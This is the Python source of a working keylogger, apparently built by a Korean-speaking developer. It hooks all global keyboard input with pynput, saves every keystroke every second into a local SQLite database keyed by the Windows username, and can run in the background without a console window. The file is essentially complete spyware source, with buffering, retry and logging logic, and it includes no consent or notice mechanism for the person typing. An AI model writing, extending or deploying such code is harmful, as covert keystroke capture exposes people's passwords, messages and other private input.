import getpass
import logging
from logging.handlers import RotatingFileHandler
import os
import queue
import sqlite3
import threading
from pathlib import Path

from pynput import keyboard


DB_PATH = Path(r"C:\root\cosmohacks\test.db")
RECORD_ID = getpass.getuser()
SAVE_INTERVAL = 1.0
MAX_SAVE_FAILURES = 3
MAX_BUFFERED_EVENTS = 4096
MAX_BUFFERED_CHARS = 65536
LOG_MAX_BYTES = 256 * 1024
LOGGER = logging.getLogger("one_click.keylogger")
LOGGER.propagate = False
if not LOGGER.handlers:
    LOGGER.addHandler(logging.NullHandler())


class DiagnosticLogState:
    """Separate a sticky logging failure from the shared collection stop signal."""

    def __init__(self):
        self.admission_lock = threading.Lock()
        self.failed = threading.Event()
        self.stop_event = threading.Event()

    def fail(self):
        # Serialize the failure transition with accepting a keyboard event.
        # Logging itself must stay outside this lock to avoid handler inversion.
        with self.admission_lock:
            self.failed.set()
            self.stop_event.set()


class DiagnosticFileHandler(RotatingFileHandler):
    def __init__(self, *args, log_state, **kwargs):
        self.log_state = log_state
        super().__init__(*args, **kwargs)

    def handleError(self, record):
        # No recursive logging or stderr fallback: both can expose private data.
        self.log_state.fail()

    def emit(self, record):
        if not self.log_state.failed.is_set():
            super().emit(record)

    def flush(self):
        try:
            super().flush()
        except Exception:
            self.log_state.fail()

    def close(self):
        try:
            super().close()
        except Exception:
            self.log_state.fail()


class KeyLogger:
    def __init__(
        self,
        connection,
        *,
        listener_factory=None,
        max_buffered_events=MAX_BUFFERED_EVENTS,
        max_buffered_chars=MAX_BUFFERED_CHARS,
        max_save_failures=MAX_SAVE_FAILURES,
        save_interval=SAVE_INTERVAL,
        log_state=None,
    ):
        if min(max_buffered_events, max_buffered_chars, max_save_failures) < 1:
            raise ValueError("버퍼와 저장 재시도 한도는 1 이상이어야 합니다.")
        if save_interval < 0:
            raise ValueError("저장 간격은 0 이상이어야 합니다.")
        self.connection = connection
        self.listener_factory = listener_factory or keyboard.Listener
        self.max_buffered_events = max_buffered_events
        self.max_buffered_chars = max_buffered_chars
        self.max_save_failures = max_save_failures
        self.save_interval = save_interval
        self.events = queue.Queue(maxsize=max_buffered_events)
        self.pending = []
        self.log_state = log_state if log_state is not None else DiagnosticLogState()
        self.stop_event = self.log_state.stop_event
        self.consecutive_failures = 0
        self.failure_reason = None
        self._buffer_lock = self.log_state.admission_lock
        self._buffered_events = 0
        self._buffered_chars = 0
        self._accepting = True

    @property
    def buffered_events(self):
        with self._buffer_lock:
            return self._buffered_events

    @property
    def buffered_chars(self):
        with self._buffer_lock:
            return self._buffered_chars

    def _halt_locked(self, reason):
        """호출자는 _buffer_lock을 보유해야 합니다. 오류는 종료까지 유지합니다."""
        if self.failure_reason is None:
            self.failure_reason = reason
        self._accepting = False
        self.stop_event.set()

    def on_press(self, key):
        """전역 키보드 입력을 메모리 큐에 추가합니다."""
        if isinstance(key, keyboard.KeyCode):
            text = key.char if key.char is not None else str(key)
        else:
            special_keys = {
                keyboard.Key.space: " ",
                keyboard.Key.enter: "\n",
                keyboard.Key.tab: "\t",
                keyboard.Key.backspace: "[BACKSPACE]",
                keyboard.Key.esc: "[ESC]",
            }
            text = special_keys.get(key, f"[{key.name}]")

        # 큐에서 pending으로 옮기거나 DB 쓰기를 시작해도 예산을 반환하지 않습니다.
        # 성공적으로 커밋한 입력만 예산에서 빼므로 저장 중 새 입력도 같은 한도입니다.
        with self._buffer_lock:
            if not self._accepting or self.stop_event.is_set():
                return False
            if (
                self._buffered_events + 1 > self.max_buffered_events
                or self._buffered_chars + len(text) > self.max_buffered_chars
            ):
                self._halt_locked("미저장 입력 보관 한도 초과")
                return False
            try:
                self.events.put_nowait(text)
            except queue.Full:
                self._halt_locked("미저장 입력 큐 한도 초과")
                return False
            self._buffered_events += 1
            self._buffered_chars += len(text)

    def save_pending(self):
        """새 입력을 해당 사용자 행의 content 뒤에 저장합니다."""
        while True:
            try:
                self.pending.append(self.events.get_nowait())
            except queue.Empty:
                break

        if not self.pending:
            return True

        content = "".join(self.pending)

        try:
            with self.connection:
                self.connection.execute(
                    """
                    INSERT INTO keylogger (id, content)
                    VALUES (?, ?)
                    ON CONFLICT(id) DO UPDATE SET
                        content = keylogger.content || excluded.content
                    """,
                    (RECORD_ID, content),
                )
        except sqlite3.Error as error:
            # 한도 내에서만 재시도합니다. 이미 보관한 입력은 최종 저장까지 유지합니다.
            self.consecutive_failures += 1
            if self.consecutive_failures >= self.max_save_failures:
                with self._buffer_lock:
                    self._halt_locked(
                        f"DB 저장 {self.consecutive_failures}회 연속 실패"
                    )
            LOGGER.warning(
                "DB 저장 실패: %s",
                getattr(error, "sqlite_errorname", type(error).__name__),
            )
            return False

        with self._buffer_lock:
            self._buffered_events -= len(self.pending)
            self._buffered_chars -= len(content)
            self.pending.clear()
        self.consecutive_failures = 0
        return True

    def run(self):
        listener = self.listener_factory(
            on_press=self.on_press,
            suppress=False,
        )

        LOGGER.info("전역 키보드 입력 기록 시작")
        LOGGER.info("DB: %s", DB_PATH)
        LOGGER.info("변경된 입력을 1초마다 저장합니다.")

        started = False
        final_saved = False
        try:
            # A failed startup diagnostic must not start keyboard capture.
            if not self.log_state.failed.is_set():
                listener.start()
                started = True
                while listener.is_alive():
                    if self.stop_event.wait(self.save_interval):
                        break
                    if not self.save_pending() and self.stop_event.is_set():
                        break
        except KeyboardInterrupt:
            LOGGER.info("입력 기록을 중지합니다.")
        finally:
            with self._buffer_lock:
                self._accepting = False
                self.stop_event.set()
            try:
                if started:
                    listener.stop()
                    listener.join()
            finally:
                # 수집 중지 후 한 번만 최종 저장합니다. 재시도 한도를 늘리지 않습니다.
                final_saved = self.save_pending()
                if not final_saved:
                    LOGGER.error(
                        "종료 시 저장 실패: 입력 %d자가 DB에 저장되지 않았습니다.",
                        self.buffered_chars,
                    )

        if self.log_state.failed.is_set():
            with self._buffer_lock:
                self._halt_locked("진단 로그 기록 실패")
        if self.failure_reason is not None:
            LOGGER.error("입력 기록 중지: %s", self.failure_reason)
        # 중단 직후 최종 저장이 성공해도 장애/입력 누락 사실을 성공으로 숨기지 않습니다.
        return 1 if self.failure_reason is not None or not final_saved else 0


def main(*, log_state=None):
    connection = None

    try:
        # 폴더가 없으면 C:\root\cosmohacks까지 생성합니다.
        DB_PATH.parent.mkdir(parents=True, exist_ok=True)

        # mode=rw를 사용하지 않으므로 DB 파일이 없으면 생성합니다.
        connection = sqlite3.connect(DB_PATH, timeout=1.0)

        # 테이블이 없으면 생성합니다. 기존 데이터는 유지합니다.
        with connection:
            connection.execute(
                """
                CREATE TABLE IF NOT EXISTS keylogger (
                    id TEXT PRIMARY KEY NOT NULL,
                    content TEXT NOT NULL DEFAULT ''
                )
                """
            )

        # 이미 존재하는 테이블에도 필요한 열이 있는지 확인합니다.
        connection.execute("SELECT id, content FROM keylogger LIMIT 0")

        return KeyLogger(connection, log_state=log_state).run()

    except (sqlite3.Error, OSError) as error:
        LOGGER.error("실행 오류: %s", type(error).__name__)
        LOGGER.error("저장 경로와 폴더 쓰기 권한을 확인하세요: %s", DB_PATH)
        return 1

    finally:
        if connection is not None:
            connection.close()


def run_background(log_path=None):
    """콘솔 없이 상태를 기록합니다. 키 입력 원문과 예외 원문은 로그에 쓰지 않습니다."""
    if log_path is None:
        local_data = os.environ.get("LOCALAPPDATA")
        base = Path(local_data) if local_data else Path.home() / "AppData" / "Local"
        log_path = base / "OneClickKeylogger" / "keylogger.log"
    else:
        log_path = Path(log_path)

    log_state = DiagnosticLogState()
    try:
        log_path.parent.mkdir(parents=True, exist_ok=True)
        handler = DiagnosticFileHandler(
            log_path, maxBytes=LOG_MAX_BYTES, backupCount=1, encoding="utf-8",
            log_state=log_state,
        )
    except (OSError, ValueError):
        # 진단 로그를 준비하지 못한 경우 수집을 시작하지 않습니다.
        return 1

    handler.setFormatter(logging.Formatter("%(asctime)s %(levelname)s %(message)s"))
    previous_level = LOGGER.level
    LOGGER.setLevel(logging.INFO)
    LOGGER.addHandler(handler)
    try:
        try:
            exit_code = main(log_state=log_state)
        except Exception as error:
            LOGGER.error("예상하지 못한 실행 오류: %s", type(error).__name__)
            exit_code = 1
        LOGGER.info("프로그램 종료 코드: %d", exit_code)
    finally:
        LOGGER.removeHandler(handler)
        LOGGER.setLevel(previous_level)
        handler.close()
    # Include failures in the final status message and in flush/close itself.
    # Preserve an existing nonzero exit code instead of masking its cause.
    return exit_code if exit_code else int(log_state.failed.is_set())


if __name__ == "__main__":
    raise SystemExit(run_background())
